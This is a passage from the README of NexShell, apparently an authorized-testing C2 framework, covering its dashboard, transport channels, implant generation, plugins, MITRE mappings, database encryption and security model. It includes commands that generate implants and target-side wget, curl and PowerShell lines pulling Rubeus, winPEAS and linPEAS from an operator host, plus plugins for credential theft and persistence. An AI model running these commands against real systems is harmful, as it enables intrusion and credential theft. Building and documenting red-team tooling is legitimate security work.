resumes. `prefers-reduced-motion` disables it. The camera state is persisted per
browser session alongside the palette and ambience.

![Orbited view](docs/images/neural-map-3d-orbit.png)

The renderer follows a curated vault-graph aesthetic, in four layers:

**Folder-aware indexes.** Every target belongs to a *directory group* derived from reported telemetry (`target_type`, tags, OS) — never from an inferred shared subnet. Each group gets an index node whose label is its hierarchy (`windows / tier0`, `linux / web`), drawn as a rounded folder marker with a member count and skeleton lines. Indexes read as the *structural* layer of the graph, the way a directory's `index.md` does in a vault graph.

**Directory groups.** Groups are coloured as families and enclosed in a soft lobed hull that hugs the real cluster instead of drawing an arbitrary bubble. Hovering a node keeps its family (group siblings + direct neighbours) in focus and fades the rest.

| Group | Derived from | Notes |
|-------|--------------|-------|
| `tier0` | domain controller / DA / `tier0` tag | reserved green — crown jewels |
| `infrastructure` | hypervisor, virtualization | reserved cyan |
| `network` | firewall, router, switch, VPN, proxy | palette |
| `data` | database, SQL, file server, NAS | reserved slate |
| `cloud` | Kubernetes, container, AWS/Azure/GCP | palette |
| `web` | web server, nginx, apache, IIS | reserved orange |
| `mail` | Exchange, SMTP | palette |
| `endpoints` | workstation, desktop, laptop | palette |
| `lab` | `lab`/`test`/`sandbox`/`dev` tags | kept apart from production |

**Curated palettes.** Six palettes ship in **Display → Palette**: *Beautiful Default* (which reserves stable semantic colours and extends into a slice for additional groups), *Catppuccin Mocha*, *Tokyo Night Moon*, *Nord Aurora*, *High Discrimination* (colour-blind aware), and *Gruvbox Dark*. Colour assignment is deterministic — ordered by group, so a palette switch never reshuffles identities.

**Living ambience.** A two-layer depth-aware dust field drifts behind and in front of the graph: 120 particles split 85/15 between a soft background bloom (parallax depth `0.18`) and a crisp foreground layer (`1.9`). The field wobbles with an organic drift term, parallaxes against the camera, and re-bases with a golden-ratio stagger when you push past a 78% coverage threshold, so zooming never pops.

![Display panel](docs/images/neural-map-display.png)

The **Display** panel exposes the reference contract directly — dust count/size/speed/drift/fade, glow, vignette, brightness, hue and saturation — plus the palette, the folder lens, and a directory-group toggle. Settings persist per browser session; *Reset to curated defaults* restores the shipped values. Every label, colour and particle count is derived locally: the dashboard still has no CDN or build step, and `prefers-reduced-motion` disables the startup bloom.

### Rich agent beacons

Enrolled agents can report operational context on registration:

| Field | Purpose |
|-------|---------|
| `target_type` | workstation, server, domain_controller, cloud, etc. |
| `integrity` | low, medium, high, system |
| `connection_port` | Port used by the beacon/session |
| `tags` | Operator or agent labels |
| `services` | Observed service inventory |
| `metadata` | Additional non-secret target context |

Core fields take precedence over flattened metadata. Sensitive metadata keys are recursively redacted before graph responses are returned.

The previous `web start` v2 dashboard has been retired. Use the terminal operator interface for normal work; the v3 browser dashboard remains available as an optional secondary view.

---

## Transport Channels

| Channel | Stealth | Use Case |
|---------|---------|----------|
| tcp | Low | Internal networks |
| tls | High | TLS 1.3 encrypted |
| http | High | HTTP POST tunneling |
| https | Maximum | HTTPS (self-signed) |
| websocket | High | Browser-like traffic |
| wss | Maximum | WS over TLS |
| doh | Maximum | DNS-over-HTTPS exfil |

Generate agents:

```bash
(NexShell)> transport agent http 10.10.14.1 8080 /api/ping 5
(NexShell)> transport agent https 10.10.14.1 8443 /api/ping
(NexShell)> transport agent powershell 10.10.14.1 8080 /api/ping
(NexShell)> transport agent python 10.10.14.1 8080 /api/ping
(NexShell)> transport agent ws 10.10.14.1 9001 /
(NexShell)> transport agent ws-python 10.10.14.1 9001 /
```

---

## Plugin Development

```python
from core.plugin import NexPlugin

class MyPlugin(NexPlugin):
    name        = "my-plugin"
    description = "Does something useful"
    author      = "you"
    version     = "1.0"
    platform    = "linux"      # linux / windows / all
    category    = "recon"      # recon / privesc / lateral
    mitre_id    = "T1082"

    def run(self, session, args: list):
        out = self._exec(session, "id; whoami; hostname")
        self.loot(out, category="auto_enum")
        self.finding(
            title          = "Low privilege shell obtained",
            description    = out[:500],
            severity       = "Info",
            recommendation = "Escalate privileges",
            mitre_id       = self.mitre_id,
        )
        self.emit("finding.created", severity="info", plugin=self.name)
        return out
```

Drop the file in `plugins/` — auto-discovered on startup with no registration needed.

---

## Engagement Templates

| Template | Type | OPSEC | Use Case |
|----------|------|-------|----------|
| internal_pentest | pentest | normal | Internal network assessment |
| external_pentest | pentest | normal | External perimeter test |
| red_team | red_team | paranoid | Full red team engagement |
| ctf | ctf | normal | CTF competitions |

---

## OPSEC Profiles

| Profile | Logging | Delay | Use Case |
|---------|---------|-------|----------|
| normal | full | none | Internal assessments |
| ghost | minimal | 0-1s | Evasion-aware tests |
| paranoid | none | 1-3s | APT simulation |

---

## Event Bus

```python
from core.event_bus import bus
bus.subscribe('session.connected', lambda **kw: print("New session!", kw))
bus.emit('finding.created', severity='high', host='10.0.0.1', title='SQLi')
```

| Event | Triggered by |
|-------|-------------|
| session.connected | New reverse shell |
| session.disconnected | Shell died |
| loot.added | New loot collected |
| finding.created | Security finding added (incl. plugins) |
| host.added | New host discovered |
| cred.discovered | Credential found |
| rule.triggered | Rule engine match |
| plugin.ran | Plugin executed |

---

## MITRE ATT&CK Coverage

| Plugin | Primary Technique | Additional Techniques |
|--------|------------------|-----------------------|
| auto-enum-linux | T1082 System Information Discovery | T1033, T1016, T1049 |
| auto-enum-windows | T1082 System Information Discovery | T1033, T1016, T1518 |
| privesc-scanner | T1548 Abuse Elevation Control | T1068, T1055 |
| cred-hunter | T1552 Unsecured Credentials | T1555, T1083 |
| network-scout | T1046 Network Service Discovery | T1018, T1135 |
| persistence-check | T1547 Boot or Logon Autostart | T1053, T1543, T1546 |
| cloud-recon | T1552.005 Cloud Instance Metadata | T1078.004, T1613 |
| ad-attack | T1558 Steal/Forge Kerberos Tickets | T1484, T1552.001 |
| container-escape | T1611 Escape to Host | T1613, T1552.005 |
| lateral-mover | T1021 Remote Services | T1550, T1558.003 |
| smart-tty-upgrade | T1059 Command & Scripting Interpreter | T1027, T1140 |
| file-transfer-engine | T1105 Ingress Tool Transfer | T1027.010, T1071 |
| persistence-engine | T1547 Boot/Logon Autostart | T1053, T1543, T1546 |
| port-sniffer | T1040 Network Sniffing | T1049, T1046 |
| local-file-sharer | T1105 Ingress Tool Transfer | T1071.001 |
| reverse-shell-gen | T1059 Command & Scripting Interpreter | T1027, T1055 |
| command-queue | T1651 Cloud Administration Command | T1059 |
| cloud-integration | T1567 Exfiltration Over Web Service | T1567.002 |

---

## Tools Directory

```
nexshell/tools/
|-- linux/     <- drop linpeas.sh, pspy64, socat, chisel, ligolo-ng here
|-- windows/   <- drop winpeas.exe, mimikatz.exe, Rubeus.exe, SharpHound.exe here
|-- scripts/   <- Custom helper scripts
`-- loot/      <- Files extracted from targets (auto-populated)
```

> The `tools/` tree ships empty (`.gitkeep` only) — binaries are operator-supplied
> and deliberately not vendored. `plugins run local-file-sharer` serves whatever
> you place there.

One-command sharing:

```bash
(NexShell)> plugins run local-file-sharer

# On target:
wget http://10.10.10.10:9001/linpeas.sh
curl -s http://10.10.10.10:9001/winpeas.exe -o winpeas.exe
powershell -c "iwr 'http://10.10.10.10:9001/Rubeus.exe' -OutFile 'Rubeus.exe'"
```

---

## Database

SQLite database at `nexshell.db` — zero configuration needed.

```bash
(NexShell)> db stats            # Show record counts
(NexShell)> db search loot admin  # Search loot
(NexShell)> db export           # Export full JSON dump
(NexShell)> db vacuum           # VACUUM (compact DB)
```

Schema tables: `sessions`, `loot`, `hosts`, `findings`, `operations`, `evidence`. Activity scope is stored on `operations.scope_ips` / `operations.scope_domains` (JSON columns), not in a separate table — `operations/scope.py` reads and `c2/scope.py` enforces it.

### Encryption at rest

Loot bodies for credential-like categories and every evidence preview are sealed
with **AES-256-GCM** before they reach SQLite; the ciphertext is bound to
`category|host` via AAD, so a value cannot be moved between records. Rows written
before this feature keep working (plaintext is passed through, encrypted values
carry an `enc:v1:` prefix).

```bash
export NEXSHELL_ATREST=sensitive   # off | sensitive (default) | all
export NEXSHELL_ATREST_KEY=/secure/media/atrest.key   # optional override
```

Key file: `~/.nexshell/atrest.key` (HKDF-SHA256 → AES-256-GCM). **Losing it
loses the encrypted loot.** Full details: [docs/SECURITY.md](docs/SECURITY.md).

---

## Artifact Integrity

`plugins/` is an auto-discovery directory — every `*.py` in it is imported with
the operator's privileges. Both plugins and payload templates are therefore
verified against a manifest before use.

```bash
python -m core.integrity init                       # Ed25519 operator key
python -m core.integrity sign plugins               # plugins/.manifest.json
python -m core.integrity sign payloads --recursive \
    --patterns "*.py,*.sh,*.ps1,*.php,*.asp,*.aspx,*.jsp,*.rb,*.pl,*.lua,*.go,*.txt,*.sct,*.vbs" \
    --output MANIFEST.json
python -m core.integrity verify plugins
```

| Env var | Values | Default |
|---|---|---|
| `NEXSHELL_PLUGIN_INTEGRITY` | `off` / `warn` / `enforce` | `warn` |
| `NEXSHELL_PAYLOAD_INTEGRITY` | `off` / `warn` / `enforce` | `warn` |

`warn` logs and continues; `enforce` refuses unsigned or mismatched files. The
runtime status is exposed to admins at `GET /api/v1/plugins/integrity`.
Shipped digest manifests cover all 58 plugins and 30 payload templates; CI fails
if they drift.

---

## Stats

```
161 Python files  *  4 control-panel files  *  ~80,800 lines  *  ~8.5 MB
59 CLI commands  *  58 professional plugins  *  30+ MITRE ATT&CK TTPs
193 automated tests  *  stdlib-only core  *  SQLite persistence  *  tools/ workspace
Wave 1 (10 plugins)  *  Wave 2 (40 plugins)  *  Wave 3 (8 plugins)
```

---

## NexShell v3 C2 Platform (Released)

The **v3 major release** transforms NexShell from a local shell operations platform into a professional, operator-controlled C2 framework:

- **FastAPI C2 Server**: Launch with `python -m c2.server`, `nexshell-c2`, or the compatibility `nexshell_c2.py` launcher.
- **Operator Control Panel**: Authenticated seven-view dashboard at `/dashboard/`, including a live neural target graph, target dossiers, task queue, credential vault, event stream, and reports.
- **Operator WebSocket API**: Authenticated `/ws/gui` event stream for desktop and web clients, plus `/ws/agent/{id}` for implants.
- **Lightweight HTTP Agent**: Zero-dependency cross-platform Python implant featuring shell command execution, base64 file upload/download, sleep control with jitter, connection backoff, and rich beacon metadata.
- **Encrypted Credential Vault**: Secure Fernet-encrypted store with NTLM, password, and token support.
- **Encryption at rest**: AES-256-GCM for credential-class loot and evidence previews, with AAD record binding.
- **Artifact signing**: Ed25519-verified plugin and payload manifests, enforced before import/render.
- **Automated Tests**: 193 unittest cases under `tests/` covering auth, config, database, payloads, plugins, rules, decisions, file transfer, log handling, POSIX/Windows port forwarding, the C2 API, dashboard/control-plane behavior, role-based access, task lifecycle persistence, agent state/cadence, the credential vault, encryption at rest, artifact integrity, payload input validation, file permissions, import safety, and the EventBus-to-WebSocket bridge. The suite passes under both `unittest` (the CI command) and `pytest`.
- **Packaging check**: CI builds a wheel and asserts the dashboard assets and plugin modules are inside it, so an installed server cannot lose its control plane.

### C2 security model

- The API binds to `127.0.0.1` by default. Remote exposure requires an explicit host/port and a TLS reverse proxy.
- No static default credentials. Set `NEXSHELL_ADMIN_PASSWORD` (12+ characters) before first start, or capture the generated one-time admin password from stderr.
- Three operator roles: `admin`, `operator`, `viewer`. **Tasking an agent, running plugins, and mutating the vault require `operator` or `admin`**; `viewer` is read-only and sees credential secrets masked as `***`.
- **Target claims deconflict a team**: `POST /agents/{id}/claim` takes a 30-minute lease, a second operator gets 409, and the audit chain records `claim.acquired` / `claim.conflict` / `claim.released`. Advisory unless `NEXSHELL_CLAIM_ENFORCE=1`.
- **Engagement scope** (`operations.scope_ips` / `scope_domains`) is enforced on tasking and plugin execution; set `NEXSHELL_SCOPE_ENFORCE=enforce` once a scope exists.
- Plaintext secret export (`/credentials/export/csv`, `/credentials/export/hashes`) and report generation with `include_creds` are operator-only. Engagement reports exclude credentials unless explicitly requested.
- Implants must present the shared `X-Agent-Key` (generated on first run and stored in `~/.nexshell/c2_config.json`). Set `NEXSHELL_AGENT_KEY` on the implant or pass `--agent-key`.
- Operator endpoints require a JWT or API key. API docs are disabled unless `--debug` is used.
- The credential vault requires `cryptography` (authenticated Fernet encryption). It **fails closed** — it never falls back to a weaker cipher.
- Plugins and payload templates are verified against a manifest before use; set `NEXSHELL_PLUGIN_INTEGRITY=enforce` / `NEXSHELL_PAYLOAD_INTEGRITY=enforce` to make that a hard boundary.
- Loot and evidence previews are encrypted at rest (`NEXSHELL_ATREST`, default `sensitive`); see [docs/SECURITY.md](docs/SECURITY.md).
- Task results are scoped to `(task_id, agent_id)`, so one implant cannot write or clear another implant's output.
- Report HTML is escaped; agent metadata is redacted before it reaches the API or the neural graph.
- Run the test suite with `python -W error::DeprecationWarning -m unittest discover -s tests -t . -v`. Two details matter: `-t .` imports `tests` as a package so the sandbox in `tests/__init__.py` redirects keys, config and the default database away from your profile; and treating `DeprecationWarning` as an error is what keeps the codebase free of `datetime.utcnow()` and similar — timestamps go through `core/timeutil.py`, which returns naive UTC so stored formats and every comparison keep working.

### Reliability notes

| Behaviour | Implementation |
|-----------|----------------|
| Beacon-safe persistence | `c2_agents` is upserted (`ON CONFLICT DO UPDATE`), never replaced — task history and credential links survive every beacon |
| Live dashboard push | Worker-thread broadcasts are marshalled onto the server loop (`c2/loop.py`); no silent event loss |
| Event log | `c2_events` is written by a single EventBus sink (`c2/event_log.py`), beacon/queue noise excluded |
| Plugin execution | Runs against a `ManagedAgent` (queue + beacon wait), registers a pollable `c2_tasks` row |
| Sleep / jitter | Server pushes `sleep_sec` / `jitter_pct`; implants apply both (`sleep`/`jitter` still honoured for older builds) |
| Session exec | Serialised per session (`_exec_lock`) so a background plugin cannot consume an operator's output |


---

## License

MIT License — for authorized security testing only.

> Warning: Use only on systems you own or have explicit written permission to test.
> This tool is intended for professional penetration testers and security researchers.
